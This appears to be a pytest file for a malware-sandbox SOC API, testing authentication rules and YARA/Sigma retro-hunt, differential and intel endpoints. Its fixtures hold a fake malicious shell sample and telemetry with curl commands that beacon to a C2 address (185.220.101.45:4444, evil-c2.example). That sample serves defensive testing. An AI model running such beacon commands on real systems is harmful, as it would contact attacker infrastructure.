"""Wave 41 Tests: Complete API RBAC enforcement, auth-safe SSE/media URLs, and secondary SOC view pipelines.

Validates:
1. Anonymous access to protected session & intel routes is rejected with 401 when AUTH_ENABLED=True
   and MALVIM_TEST_AUTH_BYPASS=0.
2. Raw `?api_key=` / `?x-api-key=` query-string credential leaks are rejected with 401.
3. `?token=<jwt>` is ONLY accepted on safe read-only GET streaming/media endpoints (/events, /screenshot,
   /report.html) and rejected on POST/mutation and non-media endpoints; malformed ?token returns 401.
4. POST /api/v1/system/token sets signed HttpOnly cookie `openware_access_token` alongside JWT JSON.
5. Valid `X-API-Key` and `Authorization: Bearer <jwt>` headers pass auth checks across sessions & intel.
6. Secondary SOC endpoints (/analysis/differential, /vault/retro_hunt Sigma+YARA, /purple_team/benchmark,
   /intel/stats, /intel/blocklist.txt) return real populated schemas against archived ThreatVault sessions.
"""

from __future__ import annotations

import hashlib
import io
import os
import shutil
import tempfile
import time
from pathlib import Path
from unittest.mock import patch

import pytest
from httpx import ASGITransport, AsyncClient

from app.api.sessions import get_manager, set_manager
from app.core.auth import create_access_token
from app.core.config import settings
from app.db.vault import ThreatVault, VaultEntry
from app.hypervisor.session_manager import SessionManager
from app.main import app


@pytest.fixture
def isolated_wave41_vault(tmp_path: Path):
    """Set up an isolated ThreatVault SQLite DB and session storage dir with 2 indexed sessions."""
    sessions_dir = tmp_path / "sessions"
    sessions_dir.mkdir(parents=True, exist_ok=True)
    db_path = tmp_path / "wave41_vault.db"

    old_vault = ThreatVault._instance
    old_sessions_dir = settings.SESSIONS_DIR
    old_manager = get_manager() if hasattr(get_manager, "__call__") else None

    ThreatVault._instance = ThreatVault(db_path=db_path)
    object.__setattr__(settings, "SESSIONS_DIR", sessions_dir)
    manager = SessionManager(sessions_dir=sessions_dir)
    set_manager(manager)

    vault = ThreatVault.get_instance()
    now = time.time()

    # Session A: Linux Alpine malicious sample
    sess_a_dir = sessions_dir / "sess_w41_alpine"
    sess_a_dir.mkdir(parents=True, exist_ok=True)
    sample_a_bytes = b"#!/bin/sh\n# wave41_yara_marker_beacon\ncurl -s http://185.220.101.45:4444/c2\n"
    (sess_a_dir / "beacon.sh").write_bytes(sample_a_bytes)
    sha_a = hashlib.sha256(sample_a_bytes).hexdigest()

    entry_a = VaultEntry(
        session_id="sess_w41_alpine",
        created_at=now - 120,
        created_at_iso="2026-12-07T10:00:00+00:00",
        sample_name="beacon.sh",
        sample_sha256=sha_a,
        sample_size=len(sample_a_bytes),
        os_profile="linux_alpine",
        verdict_score=92,
        verdict_severity="MALICIOUS",
        verdict_confidence=0.95,
        detected_rat="Mirai-Linux",
        detected_signatures=["C2 Network Beacon", "Raw TCP Socket Shell"],
        mitre_techniques=[{"id": "T1059.004", "name": "Unix Shell"}],
        ioc_summary={
            "ips": ["185.220.101.45"],
            "domains": ["evil-c2.example"],
            "urls": ["http://evil-c2.example/beacon"],
        },
        events_count=3,
        network_sinks_count=1,
        full_bundle={
            "events": [
                {
                    "seq": 1,
                    "timestamp": now - 118,
                    "category": "process",
                    "action": "exec",
                    "actor": {"pid": 1201, "ppid": 1, "exe": "/bin/sh", "cmdline": "/bin/sh /tmp/beacon.sh"},
                    "target": {"path": "/tmp/beacon.sh"},
                },
                {
                    "seq": 2,
                    "timestamp": now - 116,
                    "category": "process",
                    "action": "exec",
                    "actor": {"pid": 1205, "ppid": 1201, "exe": "/usr/bin/curl", "cmdline": "curl -s http://185.220.101.45:4444/c2"},
                    "target": {"command_line": "curl -s -X POST http://185.220.101.45:4444/beacon"},
                },
                {
                    "seq": 3,
                    "timestamp": now - 115,
                    "category": "network",
                    "action": "connect",
                    "actor": {"pid": 1205, "ppid": 1201, "exe": "/usr/bin/curl"},
                    "target": {"addr": "185.220.101.45", "port": 4444, "domain": "evil-c2.example", "protocol": "http"},
                },
            ],
            "network_sinks": [
                {
                    "id": "sink_1",
                    "protocol": "HTTP",
                    "remote_ip": "185.220.101.45",
                    "dst_port": 4444,
                    "domain": "evil-c2.example",
                    "headers": {"host": "evil-c2.example"},
                    "pid": 1205,
                }
            ],
            "dropped_files": [{"path": "/tmp/.hidden_drop", "sha256": "a" * 64}],
            "verdict": {
                "verdict": "MALICIOUS",
                "score": 92,
                "mitreTechniques": [{"id": "T1059.004", "name": "Unix Shell"}],
            },
        },
    )
    vault.archive_entry(entry_a)

    # Session B: Linux Ubuntu clean baseline
    sess_b_dir = sessions_dir / "sess_w41_ubuntu"
    sess_b_dir.mkdir(parents=True, exist_ok=True)
    sample_b_bytes = b"#!/bin/sh\necho hello_ubuntu\n"
    (sess_b_dir / "clean_hello.sh").write_bytes(sample_b_bytes)
    entry_b = VaultEntry(
        session_id="sess_w41_ubuntu",
        created_at=now - 60,
        created_at_iso="2026-12-07T10:01:00+00:00",
        sample_name="clean_hello.sh",
        sample_sha256=hashlib.sha256(sample_b_bytes).hexdigest(),
        sample_size=len(sample_b_bytes),
        os_profile="linux_ubuntu",
        verdict_score=0,
        verdict_severity="CLEAN",
        verdict_confidence=1.0,
        events_count=1,
        full_bundle={
            "events": [
                {
                    "seq": 1,
                    "timestamp": now - 59,
                    "category": "process",
                    "action": "exec",
                    "actor": {"pid": 2100, "ppid": 1, "exe": "/bin/echo", "cmdline": "echo hello_ubuntu"},
                }
            ],
            "network_sinks": [],
            "dropped_files": [],
            "verdict": {"verdict": "CLEAN", "score": 0, "mitreTechniques": []},
        },
    )
    vault.archive_entry(entry_b)

    try:
        yield tmp_path, vault, manager
    finally:
        ThreatVault._instance = old_vault
        object.__setattr__(settings, "SESSIONS_DIR", old_sessions_dir)
        if old_manager is not None:
            set_manager(old_manager)


def _without_auth_bypass():
    """Context manager disabling MALVIM_TEST_AUTH_BYPASS and enabling AUTH_ENABLED cleanly."""
    class _Ctx:
        def __enter__(self):
            self.prev_bypass = os.environ.get("MALVIM_TEST_AUTH_BYPASS")
            self.prev_auth_enabled = settings.AUTH_ENABLED
            os.environ["MALVIM_TEST_AUTH_BYPASS"] = "0"
            object.__setattr__(settings, "AUTH_ENABLED", True)
            return self

        def __exit__(self, exc_type, exc, tb):
            object.__setattr__(settings, "AUTH_ENABLED", self.prev_auth_enabled)
            if self.prev_bypass is None:
                os.environ.pop("MALVIM_TEST_AUTH_BYPASS", None)
            else:
                os.environ["MALVIM_TEST_AUTH_BYPASS"] = self.prev_bypass

    return _Ctx()


@pytest.mark.asyncio
async def test_wave41_unauthenticated_blocked_on_sessions_and_intel(isolated_wave41_vault):
    """Anonymous callers must receive 401 on sessions and intel routes when AUTH_ENABLED=True."""
    transport = ASGITransport(app=app)
    with _without_auth_bypass():
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            # 1. Protected mutation & export routes on /sessions
            r_det = await client.post(
                "/api/v1/sessions/detonate",
                files={"file": ("sample.sh", io.BytesIO(b"#!/bin/sh\necho 1\n"), "text/plain")},
            )
            assert r_det.status_code == 401

            r_exec = await client.post(
                "/api/v1/sessions/sess_w41_alpine/exec",
                json={"command": "id"},
            )
            assert r_exec.status_code == 401

            r_drop = await client.post(
                "/api/v1/sessions/sess_w41_alpine/drop",
                files={"file": ("drop.bin", io.BytesIO(b"abc"), "application/octet-stream")},
            )
            assert r_drop.status_code == 401

            r_art = await client.get("/api/v1/sessions/sess_w41_alpine/export/artifacts.zip")
            assert r_art.status_code == 401

            r_bun = await client.get("/api/v1/sessions/sess_w41_alpine/export/bundle")
            assert r_bun.status_code == 401

            r_sse = await client.get("/api/v1/sessions/sess_w41_alpine/events")
            assert r_sse.status_code == 401

            # 2. Protected /intel routes
            r_stats = await client.get("/api/v1/intel/stats")
            assert r_stats.status_code == 401

            r_block = await client.get("/api/v1/intel/blocklist.txt")
            assert r_block.status_code == 401

            # 3. Query-string ?api_key= leak must be rejected everywhere
            r_leak1 = await client.get(
                f"/api/v1/sessions/sess_w41_alpine/screenshot?api_key={settings.ANALYST_API_KEY}"
            )
            assert r_leak1.status_code == 401

            r_leak2 = await client.get(
                f"/api/v1/intel/stats?api_key={settings.ANALYST_API_KEY}"
            )
            assert r_leak2.status_code == 401


@pytest.mark.asyncio
async def test_wave41_token_query_restricted_cookie_and_valid_auth(isolated_wave41_vault):
    """Verify scoped ?token= support, HttpOnly cookie issuance, and API-key / JWT success."""
    transport = ASGITransport(app=app)
    analyst_jwt = create_access_token(user_id="w41_analyst", role="analyst")

    with _without_auth_bypass():
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            # 1. Invalid ?token= rejected on media routes
            r_bad = await client.get("/api/v1/sessions/sess_w41_alpine/screenshot?token=invalid.jwt.val")
            assert r_bad.status_code == 401

            # 2. Valid ?token= REJECTED on non-media & POST routes
            r_non_media = await client.get(f"/api/v1/intel/stats?token={analyst_jwt}")
            assert r_non_media.status_code == 401

            r_post_token = await client.post(
                f"/api/v1/sessions/sess_w41_alpine/exec?token={analyst_jwt}",
                json={"command": "id"},
            )
            assert r_post_token.status_code == 401

            # 3. Valid ?token= passes auth on read-only media route (/screenshot -> 404 for no screenshot yet, NOT 401)
            r_media_ok = await client.get(f"/api/v1/sessions/sess_w41_alpine/screenshot?token={analyst_jwt}")
            assert r_media_ok.status_code != 401 and r_media_ok.status_code != 403

            # 4. Token exchange sets signed HttpOnly cookie openware_access_token
            r_tok = await client.post(
                "/api/v1/system/token",
                json={"api_key": settings.ANALYST_API_KEY, "user_id": "soc_w41"},
            )
            assert r_tok.status_code == 200
            tok_data = r_tok.json()
            assert tok_data.get("access_token")
            assert "openware_access_token" in r_tok.cookies

            # Cookie alone authenticates GET /intel/stats (when client holds cookie)
            client.cookies.set("openware_access_token", tok_data["access_token"])
            r_cookie_stats = await client.get("/api/v1/intel/stats")
            assert r_cookie_stats.status_code == 200
            client.cookies.clear()

            # 5. X-API-Key header & Authorization Bearer header succeed
            r_key_stats = await client.get(
                "/api/v1/intel/stats",
                headers={"X-API-Key": settings.ANALYST_API_KEY},
            )
            assert r_key_stats.status_code == 200

            r_jwt_block = await client.get(
                "/api/v1/intel/blocklist.txt",
                headers={"Authorization": f"Bearer {analyst_jwt}"},
            )
            assert r_jwt_block.status_code == 200
            assert "185.220.101.45" in r_jwt_block.text
            assert "evil-c2.example" in r_jwt_block.text


@pytest.mark.asyncio
async def test_wave41_secondary_soc_views_real_sessions(isolated_wave41_vault):
    """Validate Differential, Retro-Hunt (Sigma + YARA), Purple-Team, and Intel APIs against real indexed sessions."""
    transport = ASGITransport(app=app)
    headers = {"X-API-Key": settings.ANALYST_API_KEY}

    with _without_auth_bypass():
        async with AsyncClient(transport=transport, base_url="http://test") as client:
            # 1. Differential analysis across Alpine malicious vs Ubuntu clean
            r_diff = await client.post(
                "/api/v1/analysis/differential",
                json={"session_a_id": "sess_w41_alpine", "session_b_id": "sess_w41_ubuntu"},
                headers=headers,
            )
            assert r_diff.status_code == 200, r_diff.text
            diff_json = r_diff.json()
            assert diff_json["session_a_id"] == "sess_w41_alpine"
            assert diff_json["session_b_id"] == "sess_w41_ubuntu"
            assert diff_json["verdict_score_a"] == 92
            assert diff_json["verdict_score_b"] == 0
            assert diff_json["score_delta"] != 0
            assert len(diff_json["process_diff"]) >= 2
            assert len(diff_json["network_diff"]) >= 1

            # 2. Retro-Hunt YARA matching on-disk archived sample
            yara_rule = """
rule Wave41_Beacon_Payload {
    strings:
        $marker = "wave41_yara_marker_beacon"
    condition:
        $marker
}
"""
            r_yara = await client.post(
                "/api/v1/vault/retro_hunt",
                json={"rule_type": "yara", "rule_content": yara_rule, "max_sessions": 50},
                headers=headers,
            )
            assert r_yara.status_code == 200, r_yara.text
            yara_json = r_yara.json()
            assert yara_json["matched_sessions_count"] >= 1
            assert any(m["session_id"] == "sess_w41_alpine" for m in yara_json["matches"])

            # 3. Retro-Hunt Sigma matching persisted telemetry cmdline
            sigma_rule = """
title: Wave41 Beacon Script Exec
id: wave41-0001
status: test
level: high
logsource:
    category: process_creation
detection:
    selection:
        CommandLine|contains: '/tmp/beacon.sh'
    condition: selection
"""
            r_sigma = await client.post(
                "/api/v1/vault/retro_hunt",
                json={"rule_type": "sigma", "rule_content": sigma_rule, "max_sessions": 50},
                headers=headers,
            )
            assert r_sigma.status_code == 200, r_sigma.text
            sigma_json = r_sigma.json()
            assert sigma_json["matched_sessions_count"] >= 1
            assert any(m["session_id"] == "sess_w41_alpine" for m in sigma_json["matches"])

            # 4. Purple-Team benchmark on real archived session
            r_pt = await client.post(
                "/api/v1/purple_team/benchmark",
                json={"session_id": "sess_w41_alpine"},
                headers=headers,
            )
            assert r_pt.status_code == 200, r_pt.text
            pt_json = r_pt.json()
            assert pt_json["session_id"] == "sess_w41_alpine"
            assert pt_json["total_techniques"] >= 5
            assert pt_json["detected_techniques"] >= 1
            assert pt_json["coverage_percentage"] > 0

            # 5. Intel stats populated
            r_intel = await client.get("/api/v1/intel/stats", headers=headers)
            assert r_intel.status_code == 200, r_intel.text
            intel_json = r_intel.json()
            assert intel_json.get("total_iocs", 0) >= 2
